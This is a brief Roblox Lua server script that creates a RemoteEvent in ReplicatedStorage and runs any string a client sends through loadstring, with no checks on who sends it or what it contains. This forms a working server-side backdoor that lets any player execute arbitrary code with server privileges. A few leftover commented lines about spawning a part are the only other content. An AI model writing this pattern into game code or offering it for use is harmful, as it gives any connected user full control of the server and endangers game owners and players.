local server = Instance.new("RemoteEvent",game.ReplicatedStorage)
--local part = Instance.new("Part")
server.OnServerEvent:connect(function(player,SS)
warn("loaded script")
loadstring(SS)()
--part.Parent = workspace  -- Required, otherwise the part won't appear in the game
--task.wait(1)
end)
